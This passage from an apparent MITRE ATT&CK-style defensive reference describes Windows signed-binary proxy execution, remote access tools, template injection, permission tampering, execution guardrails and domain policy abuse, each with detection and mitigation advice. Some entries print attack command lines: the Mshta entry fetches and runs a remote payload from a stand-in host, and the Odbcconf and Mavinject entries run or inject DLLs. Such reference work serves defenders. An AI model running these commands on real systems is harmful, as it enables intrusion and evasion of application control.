- Exploit Protection: Microsoft's Enhanced Mitigation Experience Toolkit (EMET) Attack Surface Reduction (ASR) feature can be used to block methods of using using trusted binaries to bypass application control.
- Filter Network Traffic: Use network appliances to filter ingress or egress traffic and perform protocol-based filtering.
- Privileged Account Management: Restrict execution of particularly vulnerable binaries to privileged accounts or groups that need to use it to lessen the opportunities for malicious usage.
- Execution Prevention: Consider using application control to prevent execution of binaries that are susceptible to abuse and not required for a given system or network.
Read more: https://attack.mitre.org/techniques/T1218

## T1218.001: System Binary Proxy Execution: Compiled HTML File
names: t1218.001; compiled html file
Tactic: stealth
Adversaries may abuse Compiled HTML files (.chm) to conceal malicious code. CHM files are commonly distributed as part of the Microsoft HTML Help system. CHM files are compressed compilations of various content such as HTML documents, images, and scripting/web related programming languages such as VBA, JScript, Java, and ActiveX. CHM content is displayed using underlying components of the Internet Explorer browser loaded by the HTML Help executable program (hh.exe).
A custom CHM file containing embedded payloads could be delivered to a victim then triggered by User Execution. CHM execution may also bypass application control on older and/or unpatched systems that do not account for execution of binaries through hh.exe.
Detect: Execution of hh.exe to open a .chm file followed by suspicious child processes or script engine invocation (VBScript, JScript, mshta, powershell).
Prevent:
- Restrict Web-Based Content: Consider blocking download/transfer and execution of potentially uncommon file types known to be used in adversary campaigns, such as CHM files
- Execution Prevention: Consider using application control to prevent execution of hh.exe if it is not required for a given system or network to prevent potential misuse by adversaries.
Read more: https://attack.mitre.org/techniques/T1218/001

## T1218.002: System Binary Proxy Execution: Control Panel
names: t1218.002; control panel
Tactic: stealth
Adversaries may abuse control.exe to proxy execution of malicious payloads. The Windows Control Panel process binary (control.exe) handles execution of Control Panel items, which are utilities that allow users to view and adjust computer settings.
Control Panel items are registered executable (.exe) or Control Panel (.cpl) files; the latter are actually renamed dynamic-link library (.dll) files that export a CPlApplet function. For ease of use, Control Panel items typically include graphical menus available to users after being registered and loaded into the Control Panel. Control Panel items can be executed directly from the command line, programmatically via an application programming interface (API) call, or by simply double-clicking the file.
Detect: Execution of control.exe or rundll32.exe with parameters pointing to CPL files, especially from non-standard directories or newly created files, followed by suspicious child process execution or registry modifications registering new Control Panel items.
Prevent:
- Restrict File and Directory Permissions: Restrict storage and execution of Control Panel items to protected directories, such as C:\Windows, rather than user directories.
- Execution Prevention: Identify and block potentially malicious and unknown .cpl files by using application control tools, like Windows Defender Application Control, AppLocker, or Software Restriction Policies where appropriate.
Read more: https://attack.mitre.org/techniques/T1218/002

## T1218.003: System Binary Proxy Execution: CMSTP
names: t1218.003
Tactic: stealth
Adversaries may abuse CMSTP to proxy execution of malicious code. The Microsoft Connection Manager Profile Installer (CMSTP.exe) is a command-line program used to install Connection Manager service profiles. CMSTP.exe accepts an installation information file (INF) as a parameter and installs a service profile leveraged for remote access connections.
Adversaries may supply CMSTP.exe with INF files infected with malicious commands. Similar to Regsvr32 / ”Squiblydoo”, CMSTP.exe may be abused to load and execute DLLs and/or COM scriptlets (SCT) from remote servers. This execution may also bypass AppLocker and other application control defenses since CMSTP.exe is a legitimate binary that may be signed by Microsoft.
CMSTP.exe can also be abused to Bypass User Account Control and execute arbitrary commands from a malicious INF through an auto-elevated COM interface.
Detect: Execution of CMSTP.exe with arguments pointing to suspicious or remote INF/SCT/DLL payloads, optionally followed by outbound network connections to untrusted IPs, process injection via COM interfaces (CMSTPLUA, CMLUAUTIL), registry modifications registering malicious profiles, or creation of suspicious INF/DLL/SCT files prior to execution.
Prevent:
- Execution Prevention: Consider using application control configured to block execution of CMSTP.exe if it is not required for a given system or network to prevent potential misuse by adversaries.
- Disable or Remove Feature or Program: CMSTP.exe may not be necessary within a given environment (unless using it for VPN connection installation).
Read more: https://attack.mitre.org/techniques/T1218/003

## T1218.004: System Binary Proxy Execution: InstallUtil
names: t1218.004
Tactic: stealth
Adversaries may use InstallUtil to proxy execution of code through a trusted Windows utility. InstallUtil is a command-line utility that allows for installation and uninstallation of resources by executing specific installer components specified in .NET binaries. The InstallUtil binary may also be digitally signed by Microsoft and located in the .NET directories on a Windows system: C:\Windows\Microsoft.NET\Framework\v<version>\InstallUtil.exe and C:\Windows\Microsoft.NET\Framework64\v<version>\InstallUtil.exe.
InstallUtil may also be used to bypass application control through use of attributes within the binary that execute the class decorated with the attribute System.ComponentModel.RunInstaller(true).
Detect: Execution of InstallUtil.exe from .NET framework directories with arguments specifying non-standard or attacker-supplied assemblies, especially when followed by suspicious child process creation or script execution.
Prevent:
- Execution Prevention: Use application control configured to block execution of InstallUtil.exe if it is not required for a given system or network to prevent potential misuse by adversaries.
- Disable or Remove Feature or Program: InstallUtil may not be necessary within a given environment.
Read more: https://attack.mitre.org/techniques/T1218/004

## T1218.005: System Binary Proxy Execution: Mshta
names: t1218.005
Tactic: stealth
Adversaries may abuse mshta.exe to proxy execution of malicious .hta files and Javascript or VBScript through a trusted Windows utility. There are several examples of different types of threats leveraging mshta.exe during initial compromise and for execution of code.
Mshta.exe is a utility that executes Microsoft HTML Applications (HTA) files. HTAs are standalone applications that execute using the same models and technologies of Internet Explorer, but outside of the browser.
Files may be executed by mshta.exe through an inline script: mshta vbscript:Close(Execute("GetObject(""script:https://webserver/payload.sct"")"))
They may also be executed directly from URLs: mshta http://webserver/payload.hta
Detect: Detection of mshta.exe execution where command-line arguments reference remote or local HTA/script content (VBScript/JScript) followed by subsequent file creation, network retrieval, or process spawning that indicates payload execution outside standard Internet Explorer security context.
Prevent:
- Execution Prevention: Use application control configured to block execution of mshta.exe if it is not required for a given system or network to prevent potential misuse by adversaries.
- Disable or Remove Feature or Program: Mshta.exe may not be necessary within a given environment since its functionality is tied to older versions of Internet Explorer that have reached end of life.
Read more: https://attack.mitre.org/techniques/T1218/005

## T1218.007: System Binary Proxy Execution: Msiexec
names: t1218.007
Tactic: stealth
Adversaries may abuse msiexec.exe to proxy execution of malicious payloads. Msiexec.exe is the command-line utility for the Windows Installer and is thus commonly associated with executing installation packages (.msi). The Msiexec.exe binary may also be digitally signed by Microsoft.
Adversaries may abuse msiexec.exe to launch local or network accessible MSI files. Msiexec.exe can also execute DLLs. Since it may be signed and native on Windows systems, msiexec.exe can be used to bypass application control solutions that do not account for its potential abuse. Msiexec.exe execution may also be elevated to SYSTEM privileges if the AlwaysInstallElevated policy is enabled.
Detect: Detection of msiexec.exe execution where command-line arguments reference remote MSI packages, UNC paths, HTTP/HTTPS URLs, or DLLs, correlated with subsequent module loads and/or network connections to previously unseen destinations.
Prevent:
- Disable or Remove Feature or Program: Consider disabling the AlwaysInstallElevated policy to prevent elevated execution of Windows Installer packages.
- Privileged Account Management: Restrict execution of Msiexec.exe to privileged accounts or groups that need to use it to lessen the opportunities for malicious usage.
Read more: https://attack.mitre.org/techniques/T1218/007

## T1218.008: System Binary Proxy Execution: Odbcconf
names: t1218.008
Tactic: stealth
Adversaries may abuse odbcconf.exe to proxy execution of malicious payloads. Odbcconf.exe is a Windows utility that allows you to configure Open Database Connectivity (ODBC) drivers and data source names. The Odbcconf.exe binary may be digitally signed by Microsoft.
Adversaries may abuse odbcconf.exe to bypass application control solutions that do not account for its potential abuse. Similar to Regsvr32, odbcconf.exe has a REGSVR flag that can be misused to execute DLLs (ex: odbcconf.exe /S /A {REGSVR "C:\Users\Public\file.dll"}).
Detect: Identifies abuse of odbcconf.exe to execute malicious DLLs using the REGSVR command flag.
Prevent:
- Disable or Remove Feature or Program: Odbcconf.exe may not be necessary within a given environment.
- Execution Prevention: Use application control configured to block execution of Odbcconf.exe if it is not required for a given system or network to prevent potential misuse by adversaries.
Read more: https://attack.mitre.org/techniques/T1218/008

## T1218.009: System Binary Proxy Execution: Regsvcs/Regasm
names: t1218.009
Tactic: stealth
Adversaries may abuse Regsvcs and Regasm to proxy execution of code through a trusted Windows utility. Regsvcs and Regasm are Windows command-line utilities that are used to register .NET Component Object Model (COM) assemblies. Both are binaries that may be digitally signed by Microsoft.
Both utilities may be used to bypass application control through use of attributes within the binary to specify code that should be run before registration or unregistration: ComRegisterFunction or ComUnregisterFunction respectively. The code with the registration and unregistration attributes will be executed even if the process is run under insufficient privileges and fails to execute.
Detect: Abuse of Regsvcs.exe or Regasm.exe to execute arbitrary code embedded in .NET assemblies via ComRegisterFunction/ComUnregisterFunction.
Prevent:
- Execution Prevention: Block execution of Regsvcs.exe and Regasm.exe if they are not required for a given system or network to prevent potential misuse by adversaries.
- Disable or Remove Feature or Program: Regsvcs and Regasm may not be necessary within a given environment.
Read more: https://attack.mitre.org/techniques/T1218/009

## T1218.010: System Binary Proxy Execution: Regsvr32
names: t1218.010
Tactic: stealth
Adversaries may abuse Regsvr32.exe to proxy execution of malicious code. Regsvr32.exe is a command-line program used to register and unregister object linking and embedding controls, including dynamic link libraries (DLLs), on Windows systems. The Regsvr32.exe binary may also be signed by Microsoft.
Detect: Detection focuses on identifying anomalous regsvr32.exe executions that deviate from normal administrative or system use.
Prevent:
- Exploit Protection: Microsoft's Enhanced Mitigation Experience Toolkit (EMET) Attack Surface Reduction (ASR) feature can be used to block regsvr32.exe from being used to bypass application control.
Read more: https://attack.mitre.org/techniques/T1218/010

## T1218.011: System Binary Proxy Execution: Rundll32
names: t1218.011
Tactic: stealth
Adversaries may abuse rundll32.exe to proxy execution of malicious code. Using rundll32.exe, vice executing directly (i.e. Shared Modules), may avoid triggering security tools that may not monitor execution of the rundll32.exe process because of allowlists or false positives from normal operations. Rundll32.exe is commonly associated with executing DLL payloads (ex: rundll32.exe {DLLname, DLLfunction}).
Rundll32.exe can also be used to execute Control Panel Item files (.cpl) through the undocumented shell32.dll functions Control_RunDLL and Control_RunDLLAsUser. Double-clicking a .cpl file also causes rundll32.exe to execute. For example, ClickOnce can be proxied through Rundll32.exe.
Detect: Detects rundll32.exe invoked with atypical arguments (.dll, .cpl, javascript:, mshtml).
Prevent:
- Exploit Protection: Microsoft's Enhanced Mitigation Experience Toolkit (EMET) Attack Surface Reduction (ASR) feature can be used to block methods of using rundll32.exe to bypass application control.
Read more: https://attack.mitre.org/techniques/T1218/011

## T1218.012: System Binary Proxy Execution: Verclsid
names: t1218.012
Tactic: stealth
Adversaries may abuse verclsid.exe to proxy execution of malicious code. Verclsid.exe is known as the Extension CLSID Verification Host and is responsible for verifying each shell extension before they are used by Windows Explorer or the Windows Shell.
Adversaries may abuse verclsid.exe to execute malicious payloads. This may be achieved by running verclsid.exe /S /C {CLSID}, where the file is referenced by a Class ID (CLSID), a unique identification number used to identify COM objects. COM payloads executed by verclsid.exe may be able to perform various malicious actions, such as loading and executing COM scriptlets (SCT) from remote servers (similar to Regsvr32). Since the binary may be signed and/or native on Windows systems, proxying execution via verclsid.exe may bypass application control solutions that do not account for its potential abuse.
Detect: Detects abuse of verclsid.exe to execute COM objects by monitoring process creation, CLSID arguments, DLLs or scriptlet engines loaded into memory, and If the CLSID points to remote SCT/HTA content, verclsid.exe makes outbound connections.
Prevent:
- Execution Prevention: Use application control configured to block execution of verclsid.exe if it is not required for a given system or network to prevent potential misuse by adversaries.
- Filter Network Traffic: Consider modifying host firewall rules to prevent egress traffic from verclsid.exe.
- Disable or Remove Feature or Program: Consider removing verclsid.exe if it is not necessary within a given environment.
Read more: https://attack.mitre.org/techniques/T1218/012

## T1218.013: System Binary Proxy Execution: Mavinject
names: t1218.013
Tactic: stealth
Adversaries may abuse mavinject.exe to proxy execution of malicious code. Mavinject.exe is the Microsoft Application Virtualization Injector, a Windows utility that can inject code into external processes as part of Microsoft Application Virtualization (App-V).
Adversaries may abuse mavinject.exe to inject malicious DLLs into running processes (i.e. Dynamic-link Library Injection), allowing for arbitrary code execution (ex. C:\Windows\system32\mavinject.exe PID /INJECTRUNNING PATH_DLL). Since mavinject.exe may be digitally signed by Microsoft, proxying execution via this method may evade detection by security products because the execution is masked under a legitimate process.
Detect: Abuse of mavinject.exe to inject DLLs or import descriptors into another running process.
Prevent:
- Disable or Remove Feature or Program: Consider removing mavinject.exe if Microsoft App-V is not used within a given environment.
- Execution Prevention: Use application control configured to block execution of mavinject.exe if it is not required for a given system or network to prevent potential misuse by adversaries.
Read more: https://attack.mitre.org/techniques/T1218/013

## T1218.014: System Binary Proxy Execution: MMC
names: t1218.014
Tactic: stealth
Adversaries may abuse mmc.exe to proxy execution of malicious .msc files. Microsoft Management Console (MMC) is a binary that may be signed by Microsoft and is used in several ways in either its GUI or in a command prompt. MMC can be used to create, open, and save custom consoles that contain administrative tools created by Microsoft, called snap-ins. These snap-ins may be used to manage Windows systems locally or remotely. MMC can also be used to open Microsoft created .msc files to manage system configuration.
For example, mmc C:\Users\foo\admintools.msc /a will open a custom, saved console msc file in author mode. Another common example is mmc gpedit.msc, which will open the Group Policy Editor application window.
Detect: Abuse of mmc.exe to execute non-Microsoft or user-staged .msc files and malicious COM CLSIDs.
Prevent:
- Disable or Remove Feature or Program: MMC may not be necessary within a given environment since it is primarily used by system administrators, not regular users or clients.
- Execution Prevention: Use application control configured to block execution of MMC if it is not required for a given system or network to prevent potential misuse by adversaries.
Read more: https://attack.mitre.org/techniques/T1218/014

## T1218.015: System Binary Proxy Execution: Electron Applications
names: t1218.015; electron applications
Tactic: stealth
Adversaries may abuse components of the Electron framework to execute malicious code. The Electron framework hosts many common applications such as Signal, Slack, and Microsoft Teams. Originally developed by GitHub, Electron is a cross-platform desktop application development framework that employs web technologies like JavaScript, HTML, and CSS. The Chromium engine is used to display web content and Node.js runs the backend code.
Detect: Abuse of Linux Electron binaries by modifying app.asar or config JS files and spawning unexpected child processes (bash, curl, python).
Prevent:
- Exploit Protection: Microsoft's Enhanced Mitigation Experience Toolkit (EMET) Attack Surface Reduction (ASR) feature can be used to block methods of using trusted binaries to bypass application control.
- Disable or Remove Feature or Program: Remove or deny access to unnecessary and potentially vulnerable software and features to prevent abuse by adversaries.
- Execution Prevention: Where possible, enforce binary and application integrity with digital signature verification to prevent untrusted code from executing.
Read more: https://attack.mitre.org/techniques/T1218/015

## T1219: Remote Access Tools
names: t1219; remote access tools
Tactic: command and control
An adversary may use legitimate remote access tools to establish an interactive command and control channel within a network. Remote access tools create a session between two trusted hosts through a graphical interface, a command line interaction, a protocol tunnel via development or management software, or hardware-level access such as KVM (Keyboard, Video, Mouse) over IP solutions. Desktop support software (usually graphical interface) and remote management software (typically command line interface) allow a user to control a computer remotely as if they are a local user inheriting the user or software permissions. This software is commonly used for troubleshooting, software installation, and system management. Adversaries may similarly abuse response features included in EDR and other defensive tools that enable remote access.
Detect: Sequence of RAT agent execution, systemd persistence, and long-lived external egress; optional interactive shells spawned from the agent.
Prevent:
- Execution Prevention: Use application control to mitigate installation and use of unapproved software that can be used for remote access.
- Filter Network Traffic: Properly configure firewalls, application firewalls, and proxies to limit outgoing traffic to sites and services used by remote access software.
- Limit Hardware Installation: Block the use of IP-based KVM devices within the network if they are not required.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures may be able to prevent traffic to remote access services.
Read more: https://attack.mitre.org/techniques/T1219

## T1219.001: Remote Access Tools: IDE Tunneling
names: t1219.001; ide tunneling
Tactic: command and control
Adversaries may abuse Integrated Development Environment (IDE) software with remote development features to establish an interactive command and control channel on target systems within a network. IDE tunneling combines SSH, port forwarding, file sharing, and debugging into a single secure connection, letting developers work on remote systems as if they were local. Unlike SSH and port forwarding, IDE tunneling encapsulates an entire session and may use proprietary tunneling protocols alongside SSH, allowing adversaries to blend in with legitimate development workflows. Some IDEs, like Visual Studio Code, also provide CLI tools (e.g., code tunnel) that adversaries may use to programmatically establish tunnels and generate web-accessible URLs for remote access. These tunnels can be authenticated through accounts such as GitHub, enabling the adversary to control the compromised system via a legitimate developer portal.
Detect: Creation of VSCode tunnel configuration file combined with interactive remote session via code CLI or ssh with JetBrains gateway.
Prevent:
- Execution Prevention: Use Group Policies to require user authentication by disabling anonymous tunnel access, preventing any unauthenticated tunnel creation or usage.
Read more: https://attack.mitre.org/techniques/T1219/001

## T1219.002: Remote Access Tools: Remote Desktop Software
names: t1219.002; remote desktop software
Tactic: command and control
An adversary may use legitimate desktop support software to establish an interactive command and control channel to target systems within networks. Desktop support software provides a graphical interface for remotely controlling another computer, transmitting the display output, keyboard input, and mouse control between devices using various protocols. Desktop support software tools, such as VNC, Team Viewer, AnyDesk, ScreenConnect, LogMein, AmmyyAdmin, and other remote monitoring and management (RMM) tools, are commonly used as legitimate technical support software and may be allowed by application control within a target environment.
Remote access modules/features may also exist as part of otherwise existing software such as Zoom or Google Chrome’s Remote Desktop.
Detect: Execution of known or custom VNC/remote desktop daemons or tunneling agents that initiate external communication after launch
Prevent:
- Disable or Remove Feature or Program: Consider disabling unnecessary remote connection functionality, including both unapproved software installations and specific features built into supported applications.
- Filter Network Traffic: Properly configure firewalls, application firewalls, and proxies to limit outgoing traffic to sites and services used by remote access software.
- Execution Prevention: Use application control to mitigate installation and use of unapproved software that can be used for remote access.
Read more: https://attack.mitre.org/techniques/T1219/002

## T1219.003: Remote Access Tools: Remote Access Hardware
names: t1219.003; remote access hardware
Tactic: command and control
An adversary may use legitimate remote access hardware to establish an interactive command and control channel to target systems within networks. These services, including IP-based keyboard, video, or mouse (KVM) devices such as TinyPilot and PiKVM, are commonly used as legitimate tools and may be allowed by peripheral device policies within a target environment.
Remote access hardware may be physically installed and used post-compromise as an alternate communications channel for redundant access or as a way to establish an interactive remote session with the target system. Using hardware-based remote access tools may allow threat actors to bypass software security solutions and gain more control over the compromised device(s).
Detect: Insertion of USB-based hardware proxies (e.g., PiKVM) which register under predictable names (e.g., tinypilot) or mount under known paths (e.g., /opt/tinypilot-privileged).
Prevent:
- Limit Hardware Installation: Block the use of IP-based KVM devices within the network if they are not required.
Read more: https://attack.mitre.org/techniques/T1219/003

## T1220: XSL Script Processing
names: t1220; xsl script processing
Tactic: stealth
Adversaries may bypass application control and obscure execution of code by embedding scripts inside XSL files. Extensible Stylesheet Language (XSL) files are commonly used to describe the processing and rendering of data within XML files. To support complex operations, the XSL standard includes support for embedded scripting in various languages.
Detect: Execution of XSL scripts via msxsl.exe or wmic.exe using embedded JScript or VBScript for proxy execution.
Prevent:
- Execution Prevention: If msxsl.exe is unnecessary, then block its execution to prevent abuse by adversaries.
Read more: https://attack.mitre.org/techniques/T1220

## T1221: Template Injection
names: t1221; template injection
Tactic: stealth
Adversaries may create or modify references in user document templates to conceal malicious code or force authentication attempts. For example, Microsoft’s Office Open XML (OOXML) specification defines an XML-based format for Office documents (.docx, xlsx, .pptx) to replace older binary formats (.doc, .xls, .ppt). OOXML files are packed together ZIP archives compromised of various XML files, referred to as parts, containing properties that collectively define how a document is rendered.
Properties within parts may reference shared public resources accessed via online URLs. For example, template properties may reference a file, serving as a pre-formatted document blueprint, that is fetched when the document is loaded.
Detect: Detection of Office or document viewer processes (e.g., winword.exe) initiating network connections to remote templates or executing scripts due to manipulated template references (e.g., embedded in .docx, .rtf, or .dotm files), followed by suspicious child process creation (e.g., PowerShell).
Prevent:
- Antivirus/Antimalware: Network/Host intrusion prevention systems, antivirus, and detonation chambers can be employed to prevent documents from fetching and/or executing malicious payloads.
- Network Intrusion Prevention: Network/Host intrusion prevention systems, antivirus, and detonation chambers can be employed to prevent documents from fetching and/or executing malicious payloads.
- User Training: Train users to identify social engineering techniques and spearphishing emails that could be used to deliver malicious documents.
- Disable or Remove Feature or Program: Consider disabling Microsoft Office macros/active content to prevent the execution of malicious payloads in documents, though this setting may not mitigate the Forced Authentication use for this technique.
Read more: https://attack.mitre.org/techniques/T1221

## T1222: File and Directory Permissions Modification
names: t1222; file and directory permissions modification
Tactic: defense impairment
Adversaries may modify file or directory permissions/attributes to evade access control lists (ACLs) and access protected files. File and directory permissions are commonly managed by ACLs configured by the file or directory owner, or users with the appropriate permissions. File and directory ACL implementations vary by platform, but generally explicitly designate which users or groups can perform which actions (read, write, execute, etc.).
Detect: Behavioral sequence of unauthorized privilege escalation via permission modification: (1) chmod/chown/setfacl process execution with suspicious parameters, (2) Targeting of critical system files or unusual permission values, (3) Correlation with non-privileged user context or unusual timing patterns, (4) Follow-on file access indicating successful permission bypass
Prevent:
- Restrict File and Directory Permissions: Applying more restrictive permissions to files and directories could prevent adversaries from modifying their access control lists.
- Privileged Account Management: Ensure critical system files as well as those known to be abused by adversaries have restrictive permissions and are owned by an appropriately privileged account, especially if access is not required by users nor will inhibit system functionality.
Read more: https://attack.mitre.org/techniques/T1222

## T1222.001: File and Directory Permissions Modification: Windows Permissions
names: t1222.001; windows permissions
Tactic: defense impairment
Adversaries may modify file or directory permissions/attributes to evade access control lists (ACLs) and access protected files. File and directory permissions are commonly managed by ACLs configured by the file or directory owner, or users with the appropriate permissions. File and directory ACL implementations vary by platform, but generally explicitly designate which users or groups can perform which actions (read, write, execute, etc.).
Windows implements file and directory ACLs as Discretionary Access Control Lists (DACLs). Similar to a standard ACL, DACLs identify the accounts that are allowed or denied access to a securable object. When an attempt is made to access a securable object, the system checks the access control entries in the DACL in order. If a matching entry is found, access to the object is granted. Otherwise, access is denied.
Detect: Multi-stage Windows DACL manipulation behavioral chain: (1) Process creation of permission-modifying utilities (icacls.exe, takeown.exe, attrib.exe, cacls.exe) or PowerShell ACL cmdlets, (2) Command-line analysis revealing privilege escalation intent through suspicious parameters (/grant, /takeown, /T, Set-Acl), (3) DACL modification events (4670) correlating with process execution, (4) Subsequent file access attempts (4663) indicating successful permission bypass, (5) Potential follow-on persistence or lateral movement activities
Prevent:
- Privileged Account Management: Ensure critical system files as well as those known to be abused by adversaries have restrictive permissions and are owned by an appropriately privileged account, especially if access is not required by users nor will inhibit system functionality.
- Restrict File and Directory Permissions: Applying more restrictive permissions to files and directories could prevent adversaries from modifying the access control lists.
Read more: https://attack.mitre.org/techniques/T1222/001

## T1222.002: File and Directory Permissions Modification: Linux and Mac Permissions
names: t1222.002; linux and mac permissions
Tactic: defense impairment
Adversaries may modify file or directory permissions/attributes to evade access control lists (ACLs) and access protected files. File and directory permissions are commonly managed by ACLs configured by the file or directory owner, or users with the appropriate permissions. File and directory ACL implementations vary by platform, but generally explicitly designate which users or groups can perform which actions (read, write, execute, etc.).
Most Linux and Linux-based platforms provide a standard set of permission groups (user, group, and other) and a standard set of permissions (read, write, and execute) that are applied to each group. While nuances of each platform’s permissions implementation may vary, most of the platforms provide two primary commands used to manipulate file and directory ACLs: chown (short for change owner), and chmod (short for change mode).
Detect: Linux permission escalation behavioral chain: (1) Process creation of permission modification utilities (chmod, chown, chgrp, setfacl) with suspicious parameters indicating privilege escalation intent, (2) System call analysis revealing direct file metadata manipulation (chmod, fchmod, chown, fchown syscalls), (3) Extended attribute and ACL modifications targeting critical system paths, (4) Temporal correlation with subsequent file access or process execution from modified locations, (5) Anomalous permission patterns deviating from system baselines
Prevent:
- Restrict File and Directory Permissions: Applying more restrictive permissions to files and directories could prevent adversaries from modifying the access control lists.
- Privileged Account Management: Ensure critical system files as well as those known to be abused by adversaries have restrictive permissions and are owned by an appropriately privileged account, especially if access is not required by users nor will inhibit system functionality.
Read more: https://attack.mitre.org/techniques/T1222/002

## T1480: Execution Guardrails
names: t1480; execution guardrails
Tactic: stealth
Adversaries may use execution guardrails to constrain execution or actions based on adversary supplied and environment specific conditions that are expected to be present on the target. Guardrails ensure that a payload only executes against an intended target and reduces collateral damage from an adversary’s campaign. Values an adversary can provide about a target system or environment to use as guardrails may include specific network share names, attached physical devices, files, joined Active Directory (AD) domains, and local/external IP addresses.
Detect: Linux environmental validation behavioral chain: (1) Intensive system enumeration through command execution (uname, hostname, ifconfig, lsblk, mount), (2) File system reconnaissance targeting specific paths, network configurations, and installed packages, (3) Process and user enumeration to validate target environment characteristics, (4) Conditional script execution or binary activation based on environmental criteria, (5) Network connectivity validation and external IP address resolution for geolocation verification
Prevent:
- Do Not Mitigate: Execution Guardrails likely should not be mitigated with preventative controls because it may protect unintended targets from being compromised.
Read more: https://attack.mitre.org/techniques/T1480

## T1480.001: Execution Guardrails: Environmental Keying
names: t1480.001; environmental keying
Tactic: stealth
Adversaries may environmentally key payloads or other features of malware to evade defenses and constraint execution to a specific target environment. Environmental keying uses cryptography to constrain execution or actions based on adversary supplied environment specific conditions that are expected to be present on the target. Environmental keying is an implementation of Execution Guardrails that utilizes cryptographic techniques for deriving encryption/decryption keys from specific types of values in a given computing environment.
Detect: Linux environmental keying behavioral chain: (1) System information gathering through native commands (uname, hostname, id, whoami, ifconfig/ip) and file system enumeration, (2) Network configuration discovery (route tables, DNS settings, network interfaces), (3) Filesystem and mount point analysis for target-specific directories or devices, (4) Process and service enumeration to identify target-specific software, (5) Cryptographic library usage correlation with collected environmental data, (6) Payload execution following successful environmental validation
Prevent:
- Do Not Mitigate: Environmental Keying likely should not be mitigated with preventative controls because it may protect unintended targets from being compromised via confusion of keys by the adversary.
Read more: https://attack.mitre.org/techniques/T1480/001

## T1480.002: Execution Guardrails: Mutual Exclusion
names: t1480.002; mutual exclusion
Tactic: stealth
Adversaries may constrain execution or actions based on the presence of a mutex associated with malware. A mutex is a locking mechanism used to synchronize access to a resource. Only one thread or process can acquire a mutex at a given time.
While local mutexes only exist within a given process, allowing multiple threads to synchronize access to a resource, system mutexes can be used to synchronize the activities of multiple processes. By creating a unique system mutex associated with a particular malware, adversaries can verify whether or not a system has already been compromised.
In Linux environments, malware may instead attempt to acquire a lock on a mutex file. If the malware is able to acquire the lock, it continues to execute; if it fails, it exits to avoid creating a second instance of itself.
Mutex names may be hard-coded or dynamically generated using a predictable algorithm.
Detect: File lock acquired via open() + flock() or lockf() on predictable path (e.g., /tmp/.lock123) followed by conditional early exit or divergent process behavior.
Prevent:
- Do Not Mitigate: Execution Guardrails likely should not be mitigated with preventative controls because it may protect unintended targets from being compromised.
Read more: https://attack.mitre.org/techniques/T1480/002

## T1482: Domain Trust Discovery
names: t1482; domain trust discovery
Tactic: discovery
Adversaries may attempt to gather information on domain trust relationships that may be used to identify lateral movement opportunities in Windows multi-domain/forest environments. Domain trusts provide a mechanism for a domain to allow access to resources based on the authentication procedures of another domain. Domain trusts allow the users of the trusted domain to access resources in the trusting domain. The information discovered may help the adversary conduct SID-History Injection, Pass the Ticket, and Kerberoasting. Domain trusts can be enumerated using the DSEnumerateDomainTrusts() Win32 API call, .NET methods, and LDAP. The Windows utility Nltest is known to be used by adversaries to enumerate domain trusts.
Detect: Adversary uses nltest, PowerShell, or Win32/.NET API to enumerate domain trust relationships (via DSEnumerateDomainTrusts, GetAllTrustRelationships, or LDAP queries), followed by discovery or authentication staging.
Prevent:
- Audit: Map the trusts within existing domains/forests and keep trust relationships to a minimum.
- Network Segmentation: Employ network segmentation for sensitive domains..
Read more: https://attack.mitre.org/techniques/T1482

## T1484: Domain or Tenant Policy Modification
names: t1484; domain or tenant policy modification
Tactic: defense impairment, privilege escalation
Adversaries may modify the configuration settings of a domain or identity tenant to evade defenses and/or escalate privileges in centrally managed environments. Such services provide a centralized means of managing identity resources such as devices and accounts, and often include configuration settings that may apply between domains or tenants such as trust relationships, identity syncing, or identity federation.
Modifications to domain or tenant settings may include altering domain Group Policy Objects (GPOs) in Microsoft Active Directory (AD) or changing trust settings for domains, including federation trust relationships between domains or tenants.
Detect: Adversary modifies Group Policy Objects (GPOs), domain trust, or directory service objects via GUI, CLI, or programmatic APIs.
Prevent:
- Audit: Identify and correct GPO permissions abuse opportunities (ex: GPO modification privileges) using auditing tools such as BloodHound (version 1.5.1 and later).
- Privileged Account Management: Use least privilege and protect administrative access to the Domain Controller and Active Directory Federation Services (AD FS) server.
- User Account Management: Consider implementing WMI and security filtering to further tailor which users and computers a GPO will apply to.
Read more: https://attack.mitre.org/techniques/T1484

## T1484.001: Domain or Tenant Policy Modification: Group Policy Modification
names: t1484.001; group policy modification
Tactic: defense impairment, privilege escalation
Adversaries may modify Group Policy Objects (GPOs) to subvert the intended discretionary access controls for a domain, usually with the intention of escalating privileges on the domain. Group policy allows for centralized management of user and computer settings in Active Directory (AD). GPOs are containers for group policy settings made up of files stored within a predictable network path \<DOMAIN>\SYSVOL\<DOMAIN>\Policies\.
Like other objects in AD, GPOs have access controls associated with them. By default all user accounts in the domain have permission to read GPOs. It is possible to delegate GPO access control permissions, e.g. write access, to specific users or groups in the domain.
Detect: Adversary modifies GPO containers or files under SYSVOL using LDAP, ADSI, PowerShell (e.g., New-GPOImmediateTask) or GUI tools.
Prevent:
- Audit: Identify and correct GPO permissions abuse opportunities (ex: GPO modification privileges) using auditing tools such as BloodHound (version 1.5.1 and later).
- User Account Management: Consider implementing WMI and security filtering to further tailor which users and computers a GPO will apply to.
Read more: https://attack.mitre.org/techniques/T1484/001

## T1484.002: Domain or Tenant Policy Modification: Trust Modification
names: t1484.002; trust modification
Tactic: defense impairment, privilege escalation
Adversaries may add new domain trusts, modify the properties of existing domain trusts, or otherwise change the configuration of trust relationships between domains and tenants to evade defenses and/or elevate privileges.Trust details, such as whether or not user identities are federated, allow authentication and authorization properties to apply between domains or tenants for the purpose of accessing shared resources. These trust objects may include accounts, credentials, and other authentication material applied to servers, tokens, and domains.
Detect: Adversary modifies Active Directory domain trust settings via netdom, nltest, or PowerShell to add new domain trust or alter federation.
Prevent:
- Privileged Account Management: Use the principal of least privilege and protect administrative access to domain trusts and identity tenants.
- User Account Management: In cloud environments, limit permissions to create new identity providers to only those accounts that require them.
Read more: https://attack.mitre.org/techniques/T1484/002

## T1485: Data Destruction
names: t1485; data destruction
Tactic: impact
Adversaries may destroy data and files on specific systems or in large numbers on a network to interrupt availability to systems, services, and network resources. Data destruction is likely to render stored data irrecoverable by forensic techniques through overwriting files or data on local and remote drives. Common operating system file deletion commands such as del and rm often only remove pointers to files without wiping the contents of the files themselves, making the files recoverable by proper forensic methodology. This behavior is distinct from Disk Content Wipe and Disk Structure Wipe because individual files are destroyed rather than sections of a storage disk or the disk's logical structure.
